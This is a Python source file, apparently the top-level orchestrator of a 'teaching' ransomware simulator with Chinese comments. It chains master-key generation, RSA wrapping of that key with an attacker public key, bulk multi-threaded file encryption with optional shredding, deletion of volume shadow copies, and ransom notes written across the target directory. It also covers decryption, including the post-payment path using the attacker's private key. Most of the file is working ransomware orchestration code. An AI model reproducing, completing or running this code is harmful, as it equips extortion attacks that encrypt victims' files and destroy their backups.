"""
master.py —— 顶层编排器

把密钥生成、加密、卷影删除、赎金信、解密串成完整攻击链与恢复链。

典型用法（攻击链）：
    sim = Simulator(target_dir, attacker_pub_pem=...)   # 无公钥则自动生成
    sim.run_attack()                                    # 加密 + 删卷影 + 写赎金信

典型用法（恢复链）：
    sim = Simulator(target_dir)
    sim.run_decrypt("victim.key")                       # 或传入 master key 文件
"""

from __future__ import annotations

import os
import sys
from dataclasses import dataclass, field
from typing import List, Optional

from .crypto_engine import CryptoEngine, MalwareKeyError
from .scanner import FileScanner, ScanOptions, DEFAULT_EXTENSIONS
from .encryptor import Encryptor, EncryptionStats
from .decryptor import Decryptor, DecryptionStats
from .shadow import ShadowKiller, ShadowResult
from .ransomnote import RansomNote, NoteRenderer

KEYFILE_NAME = "victim.key"
RSA_PRIV_NAME = "attacker_private.pem"
RSA_PUB_NAME = "attacker_public.pem"


@dataclass
class AttackReport:
    victim_id: str = ""
    keyfile_path: str = ""
    master_key_hex: str = ""
    encryption: Optional[EncryptionStats] = None
    shadow: Optional[ShadowResult] = None
    notes: List[str] = field(default_factory=list)


class Simulator:
    """勒索模块总控。"""

    def __init__(self, target_dir: str, attacker_pub_pem: Optional[bytes] = None,
                 threads: int = 8, shred: bool = False, extensions: Optional[set] = None,
                 max_size: int = 0, dry_run_shadow: bool = True, verbose: bool = False):
        self.target_dir = os.path.abspath(target_dir)
        self.attacker_pub_pem = attacker_pub_pem
        self.threads = threads
        self.shred = shred
        self.dry_run_shadow = dry_run_shadow
        self.verbose = verbose
        self.scan_options = ScanOptions(
            extensions=extensions or set(DEFAULT_EXTENSIONS),
            max_size=max_size,
        )
        self._keyfile_path = os.path.join(self.target_dir, KEYFILE_NAME)

    # ---------------------------------------------------------------- 攻击链

    def run_attack(self, keyfile_dir: Optional[str] = None,
                   note_recursive: bool = False) -> AttackReport:
        """执行完整攻击链：生成密钥 → 加密 → 删卷影 → 写赎金信。"""
        report = AttackReport()

        # 1. 生成 master key 与受害者 ID
        master_key = CryptoEngine.generate_master_key()
        victim_id = CryptoEngine.make_victim_id()

        # 2. 用攻击者公钥封装 master key（若无公钥则临时生成，教学环境可解开）
        if self.attacker_pub_pem is None:
            priv_pem, pub_pem = CryptoEngine.generate_rsa_keypair()
            self.attacker_pub_pem = pub_pem
            # 教学环境：把私钥也留在 keyfile 旁，方便演示解密
            priv_path = os.path.join(self.target_dir, RSA_PRIV_NAME)
            with open(priv_path, "wb") as fh:
                fh.write(priv_pem)
            pub_path = os.path.join(self.target_dir, RSA_PUB_NAME)
            with open(pub_path, "wb") as fh:
                fh.write(pub_pem)
            if self.verbose:
                print(f"[*] 已生成攻击者密钥对：{priv_path} / {pub_path}")

        wrapped = CryptoEngine.wrap_master_key(master_key, self.attacker_pub_pem)

        # 3. 写 victim.key（放在加密目录，含教学用的 master_key 明文）
        keyfile_dir = keyfile_dir or self.target_dir
        os.makedirs(keyfile_dir, exist_ok=True)
        keyfile_path = os.path.join(keyfile_dir, KEYFILE_NAME)
        keyfile = CryptoEngine.build_keyfile(master_key, wrapped, victim_id)
        with open(keyfile_path, "wb") as fh:
            fh.write(keyfile)
        self._keyfile_path = keyfile_path
        report.keyfile_path = keyfile_path
        report.victim_id = victim_id
        report.master_key_hex = master_key.hex()
        if self.verbose:
            print(f"[*] 受害者 ID: {victim_id}")
            print(f"[*] master key (教学留档): {master_key.hex()}")

        # 4. 批量加密
        scanner = FileScanner(self.scan_options)
        enc = Encryptor(master_key, threads=self.threads, shred=self.shred,
                        verbose=self.verbose)
        report.encryption = enc.run(self.target_dir, scanner)

        # 5. 删除卷影副本
        shadow = ShadowKiller(dry_run=self.dry_run_shadow)
        report.shadow = shadow.kill()
        if self.verbose:
            for line in report.shadow.output:
                print(f"  {line}")

        # 6. 写赎金信
        note = RansomNote(victim_id=victim_id)
        renderer = NoteRenderer(note)
        report.notes = renderer.write(self.target_dir, recursive=note_recursive)
        if self.verbose:
            print(f"[*] 赎金信已写入 {len(report.notes)} 个文件")

        return report

    # ---------------------------------------------------------------- 恢复链

    def run_decrypt(self, keyfile_path: Optional[str] = None,
                    master_key: Optional[bytes] = None,
                    dry_run: bool = False) -> DecryptionStats:
        """解密恢复。优先用传入 master_key，否则从 keyfile 读取。"""
        if master_key is None:
            keyfile_path = keyfile_path or self._keyfile_path
            if not os.path.exists(keyfile_path):
                raise MalwareKeyError(f"找不到密钥文件: {keyfile_path}")
            with open(keyfile_path, "rb") as fh:
                doc = CryptoEngine.load_keyfile(fh.read())
            master_key = doc["master_key"]

        if not CryptoEngine.verify_master_key(master_key):
            # 仅提示，仍尝试解密（verify 只做探针，不阻断）
            if self.verbose:
                print("[!] master key 探针校验未通过，可能是错误密钥")

        dec = Decryptor(master_key, threads=self.threads, verbose=self.verbose)
        return dec.run(self.target_dir, dry_run=dry_run)

    def decrypt_with_attacker_key(self, private_pem: bytes,
                                  keyfile_path: Optional[str] = None,
                                  dry_run: bool = False) -> DecryptionStats:
        """用攻击者私钥解封 master key 后解密（真实勒索的"付款后"路径）。"""
        keyfile_path = keyfile_path or self._keyfile_path
        with open(keyfile_path, "rb") as fh:
            doc = CryptoEngine.load_keyfile(fh.read())
        master_key = CryptoEngine.unwrap_master_key(doc["wrapped_key"], private_pem)
        return self.run_decrypt(master_key=master_key, dry_run=dry_run)
